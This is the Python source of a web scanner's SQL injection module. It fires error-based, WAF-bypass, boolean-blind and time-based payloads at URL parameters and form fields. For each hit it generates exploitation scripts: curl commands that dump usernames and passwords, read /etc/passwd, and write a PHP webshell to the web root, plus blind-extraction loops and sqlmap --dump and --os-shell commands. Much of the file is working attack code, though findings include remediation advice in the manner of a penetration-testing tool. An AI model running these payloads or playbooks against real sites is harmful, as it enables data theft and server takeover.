import re
import time
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from .base import BaseScanner
from ..models import Vulnerability, Severity, VulnType, Form
from ..payloads import SQLI_ERROR, SQLI_BLIND, SQLI_TIME, SQLI_WAF_BYPASS, SQL_ERRORS

class SQLiScanner(BaseScanner):
    def scan(self, urls: list[str], forms: list[Form]) -> list[Vulnerability]:
        vulns = []
        for url in urls:
            vulns.extend(self._url(url))
        for form in forms:
            vulns.extend(self._form(form))
        return vulns

    def _url(self, url: str) -> list[Vulnerability]:
        vulns = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        if not params:
            return vulns

        self.log(f"SQLi → {url[:60]}...")

        for param in params:
            orig = params[param][0] if params[param] else ""
            
            v = self._error_based(url, param, orig)
            if v:
                vulns.append(v)
                continue
            
            if self.config.aggressive:
                v = self._waf_bypass(url, param, orig)
                if v:
                    vulns.append(v)
                    continue
            
            v = self._blind(url, param, orig)
            if v:
                vulns.append(v)
                continue
            
            if self.config.aggressive:
                v = self._time_based(url, param, orig)
                if v:
                    vulns.append(v)

        return vulns

    def _form(self, form: Form) -> list[Vulnerability]:
        vulns = []
        if not form.fields:
            return vulns

        self.log(f"SQLi Form → {form.action[:50]}...")

        for field in form.fields:
            if field.field_type in ('submit', 'button', 'image', 'reset', 'file'):
                continue

            base_data = {f.name: f.value or 'test' for f in form.fields if f.name}

            for payload in SQLI_ERROR[:30]:
                data = base_data.copy()
                data[field.name] = (field.value or '') + payload

                r = self.post(form.action, data) if form.method == 'POST' else self.get(f"{form.action}?{urlencode(data)}")

                if r and self._has_error(r.text):
                    vulns.append(Vulnerability(
                        vuln_type=VulnType.SQLI_ERROR,
                        severity=Severity.HIGH,
                        url=form.action,
                        param=field.name,
                        payload=payload,
                        evidence=self._extract_error(r.text),
                        description=f"Error-based SQLi in form field '{field.name}'",
                        impact="Full database access. Attacker can read, modify, delete data. Potential RCE via xp_cmdshell or INTO OUTFILE.",
                        remediation="Use parameterized queries/prepared statements. Never concatenate user input. Use ORM with proper escaping.",
                        exploit=self._exploit_form(form, field.name, payload),
                        cvss=8.6,
                        confidence=0.95,
                        request=f"POST {form.action}\n{field.name}={payload}",
                    ))
                    self.log(f"SQLi: {field.name}", "vuln")
                    break

        return vulns

    def _error_based(self, url: str, param: str, orig: str) -> Vulnerability | None:
        for payload in SQLI_ERROR:
            r = self.get(self._inject(url, param, orig + payload))
            if r and self._has_error(r.text):
                self.log(f"SQLi Error: {param}", "vuln")
                return Vulnerability(
                    vuln_type=VulnType.SQLI_ERROR,
                    severity=Severity.HIGH,
                    url=url,
                    param=param,
                    payload=payload,
                    evidence=self._extract_error(r.text),
                    description=f"Error-based SQL injection in '{param}'",
                    impact="Full database access. Read sensitive data, modify records, potential RCE.",
                    remediation="Use prepared statements. Input validation. Disable verbose errors.",
                    exploit=self._exploit_error(url, param, orig),
                    cvss=8.6,
                    confidence=0.95,
                    request=self._inject(url, param, orig + payload),
                )
        return None

    def _waf_bypass(self, url: str, param: str, orig: str) -> Vulnerability | None:
        for payload in SQLI_WAF_BYPASS:
            r = self.get(self._inject(url, param, orig + payload))
            if r and self._has_error(r.text):
                self.log(f"SQLi WAF Bypass: {param}", "vuln")
                return Vulnerability(
                    vuln_type=VulnType.SQLI_ERROR,
                    severity=Severity.HIGH,
                    url=url,
                    param=param,
                    payload=payload,
                    evidence=self._extract_error(r.text),
                    description=f"SQLi with WAF bypass in '{param}'",
                    impact="Bypassed security controls. Full database compromise.",
                    remediation="Fix underlying SQLi. Improve WAF rules. Use parameterized queries.",
                    exploit=self._exploit_error(url, param, orig),
                    cvss=9.0,
                    confidence=0.9,
                )
        return None

    def _blind(self, url: str, param: str, orig: str) -> Vulnerability | None:
        for true_p, false_p in SQLI_BLIND:
            r_true = self.get(self._inject(url, param, orig + true_p))
            r_false = self.get(self._inject(url, param, orig + false_p))

            if r_true and r_false:
                diff = abs(len(r_true.text) - len(r_false.text))
                status_diff = r_true.status_code != r_false.status_code

                if diff > 30 or status_diff:
                    self.log(f"Blind SQLi: {param}", "vuln")
                    return Vulnerability(
                        vuln_type=VulnType.SQLI_BLIND,
                        severity=Severity.HIGH,
                        url=url,
                        param=param,
                        payload=f"TRUE: {true_p}\nFALSE: {false_p}",
                        evidence=f"Response diff: {diff} bytes | Status diff: {status_diff}",
                        description=f"Boolean-based blind SQLi in '{param}'",
                        impact="Data extraction via boolean inference. Slower but full DB access.",
                        remediation="Use prepared statements.",
                        exploit=self._exploit_blind(url, param, orig),
                        cvss=8.1,
                        confidence=0.8,
                    )
        return None

    def _time_based(self, url: str, param: str, orig: str) -> Vulnerability | None:
        baseline = []
        for _ in range(2):
            t = time.time()
            self.get(url)
            baseline.append(time.time() - t)
        avg = sum(baseline) / len(baseline)

        for payload in SQLI_TIME:
            t = time.time()
            self.get(self._inject(url, param, orig + payload))
            elapsed = time.time() - t

            if elapsed > avg + 4:
                t2 = time.time()
                self.get(self._inject(url, param, orig + payload))
                elapsed2 = time.time() - t2

                if elapsed2 > avg + 4:
                    self.log(f"Time SQLi: {param}", "vuln")
                    return Vulnerability(
                        vuln_type=VulnType.SQLI_TIME,
                        severity=Severity.HIGH,
                        url=url,
                        param=param,
                        payload=payload,
                        evidence=f"Delay: {elapsed:.1f}s / {elapsed2:.1f}s (baseline: {avg:.1f}s)",
                        description=f"Time-based blind SQLi in '{param}'",
                        impact="Data extraction via time delays. Full DB access.",
                        remediation="Use prepared statements.",
                        exploit=self._exploit_time(url, param, orig),
                        cvss=8.1,
                        confidence=0.85,
                    )
        return None

    def _has_error(self, text: str) -> bool:
        return any(re.search(p, text, re.IGNORECASE) for p in SQL_ERRORS)

    def _extract_error(self, text: str) -> str:
        for p in SQL_ERRORS:
            m = re.search(p, text, re.IGNORECASE)
            if m:
                s, e = max(0, m.start()-50), min(len(text), m.end()+150)
                return text[s:e].strip()
        return "SQL error detected"

    def _inject(self, url: str, param: str, value: str) -> str:
        p = urlparse(url)
        params = parse_qs(p.query, keep_blank_values=True)
        params[param] = [value]
        return urlunparse((p.scheme, p.netloc, p.path, '', urlencode(params, doseq=True), ''))

    def _exploit_error(self, url: str, param: str, orig: str) -> str:
        parsed = urlparse(url)
        return f"""# Error-based SQLi - Parameter: {param}
# Vulnerable URL: {url}

# 1. DATABASE VERSION
curl.exe "{self._inject(url, param, orig + "' UNION SELECT NULL,@@version-- -")}"
curl.exe "{self._inject(url, param, orig + "' UNION SELECT NULL,version()-- -")}"

# 2. CURRENT USER & DATABASE
curl.exe "{self._inject(url, param, orig + "' UNION SELECT NULL,user()-- -")}"
curl.exe "{self._inject(url, param, orig + "' UNION SELECT NULL,database()-- -")}"

# 3. LIST ALL DATABASES
curl.exe "{self._inject(url, param, orig + "' UNION SELECT NULL,GROUP_CONCAT(schema_name) FROM information_schema.schemata-- -")}"

# 4. LIST TABLES IN CURRENT DB
curl.exe "{self._inject(url, param, orig + "' UNION SELECT NULL,GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()-- -")}"

# 5. LIST COLUMNS IN 'users' TABLE
curl.exe "{self._inject(url, param, orig + "' UNION SELECT NULL,GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='users'-- -")}"

# 6. DUMP USERS TABLE
curl.exe "{self._inject(url, param, orig + "' UNION SELECT NULL,GROUP_CONCAT(username,0x3a,password) FROM users-- -")}"

# 7. READ LOCAL FILE
curl.exe "{self._inject(url, param, orig + "' UNION SELECT NULL,LOAD_FILE('/etc/passwd')-- -")}"
curl.exe "{self._inject(url, param, orig + "' UNION SELECT NULL,LOAD_FILE('C:/Windows/win.ini')-- -")}"

# 8. WRITE WEBSHELL (requires FILE privilege)
curl.exe "{self._inject(url, param, orig + "' UNION SELECT NULL,'<?php system($_GET[c]);?>' INTO OUTFILE '/var/www/html/shell.php'-- -")}"
# Then: curl.exe "https://{parsed.netloc}/shell.php?c=id"

# SQLMAP (recommended for full exploitation)
sqlmap -u "{url}" -p {param} --batch --dbs
sqlmap -u "{url}" -p {param} --batch -D <dbname> --tables
sqlmap -u "{url}" -p {param} --batch -D <dbname> -T users --dump
sqlmap -u "{url}" -p {param} --batch --os-shell
"""

    def _exploit_blind(self, url: str, param: str, orig: str) -> str:
        return f"""# Boolean-based Blind SQLi - Parameter: {param}
# Vulnerable URL: {url}

# 1. CONFIRM INJECTION (compare response sizes)
curl.exe -s -o /dev/null -w "%{{size_download}}" "{self._inject(url, param, orig + "' AND '1'='1")}"
curl.exe -s -o /dev/null -w "%{{size_download}}" "{self._inject(url, param, orig + "' AND '1'='2")}"

# 2. CHECK IF 'admin' USER EXISTS
curl.exe "{self._inject(url, param, orig + "' AND (SELECT COUNT(*) FROM users WHERE username='admin')>0-- -")}"

# 3. GET PASSWORD LENGTH
for i in $(seq 1 50); do
  resp=$(curl.exe -s "{self._inject(url, param, orig + "' AND (SELECT LENGTH(password) FROM users WHERE username='admin')=$i-- -")}")
  if [[ "$resp" =~ "expected_true_response" ]]; then
    echo "Password length: $i"
    break
  fi
done

# 4. EXTRACT PASSWORD CHAR BY CHAR
for pos in $(seq 1 32); do
  for char in a b c d e f 0 1 2 3 4 5 6 7 8 9; do
    resp=$(curl.exe -s "{self._inject(url, param, orig + "' AND SUBSTRING((SELECT password FROM users WHERE username='admin'),$pos,1)='$char'-- -")}")
    if [[ "$resp" =~ "expected_true_response" ]]; then
      echo -n "$char"
      break
    fi
  done
done

# SQLMAP AUTOMATION (much faster)
sqlmap -u "{url}" -p {param} --technique=B --batch --dbs
sqlmap -u "{url}" -p {param} --technique=B --batch -D <dbname> -T users --dump
"""

    def _exploit_time(self, url: str, param: str, orig: str) -> str:
        return f"""# Time-based Blind SQLi - Parameter: {param}
# Vulnerable URL: {url}

# 1. CONFIRM INJECTION (5s delay = vulnerable)
time curl.exe -s "{self._inject(url, param, orig + "' AND SLEEP(5)-- -")}"
time curl.exe -s "{self._inject(url, param, orig + "'; WAITFOR DELAY '0:0:5'-- -")}"

# 2. CHECK IF 'admin' USER EXISTS (5s = yes)
time curl.exe -s "{self._inject(url, param, orig + "' AND IF((SELECT COUNT(*) FROM users WHERE username='admin')>0,SLEEP(5),0)-- -")}"

# 3. GET PASSWORD LENGTH
for i in $(seq 1 50); do
  start=$(date +%s)
  curl.exe -s "{self._inject(url, param, orig + "' AND IF((SELECT LENGTH(password) FROM users LIMIT 1)=$i,SLEEP(3),0)-- -")}" > /dev/null
  elapsed=$(($(date +%s) - start))
  if [ $elapsed -ge 3 ]; then
    echo "Password length: $i"
    break
  fi
done

# 4. EXTRACT PASSWORD (slow but works)
for pos in $(seq 1 32); do
  for char in {{a..z}} {{0..9}}; do
    start=$(date +%s)
    curl.exe -s "{self._inject(url, param, orig + "' AND IF(SUBSTRING((SELECT password FROM users LIMIT 1),$pos,1)='$char',SLEEP(2),0)-- -")}" > /dev/null
    elapsed=$(($(date +%s) - start))
    if [ $elapsed -ge 2 ]; then
      echo -n "$char"
      break
    fi
  done
done

# SQLMAP TIME-BASED (recommended - much faster with optimizations)
sqlmap -u "{url}" -p {param} --technique=T --batch --dbs --time-sec=2
sqlmap -u "{url}" -p {param} --technique=T --batch -D <dbname> -T users --dump
"""

    def _exploit_form(self, form: Form, field: str, payload: str) -> str:
        method = form.method.upper()
        all_fields = "&".join([f"{f.name}={f.value or 'test'}" for f in form.fields if f.name])
        
        return f"""# Form-based SQLi
# URL: {form.action}
# Method: {method}
# Vulnerable field: {field}

# 1. MANUAL TEST
curl.exe -X {method} "{form.action}" -d "{all_fields.replace(f'{field}=test', f'{field}={payload}')}"

# 2. DATABASE ENUMERATION
curl.exe -X {method} "{form.action}" -d "{field}=' UNION SELECT NULL,@@version-- -"
curl.exe -X {method} "{form.action}" -d "{field}=' UNION SELECT NULL,GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()-- -"

# 3. DUMP DATA
curl.exe -X {method} "{form.action}" -d "{field}=' UNION SELECT NULL,GROUP_CONCAT(username,0x3a,password) FROM users-- -"

# SQLMAP ON FORM
sqlmap -u "{form.action}" --method={method} --data="{all_fields}" -p {field} --batch --dbs
sqlmap -u "{form.action}" --method={method} --data="{all_fields}" -p {field} --batch -D <db> -T users --dump

# BURP REQUEST
{method} {form.action} HTTP/1.1
Host: {urlparse(form.action).netloc}
Content-Type: application/x-www-form-urlencoded

{all_fields.replace(f'{field}=test', f"{field}=' UNION SELECT username,password FROM users-- -")}
"""
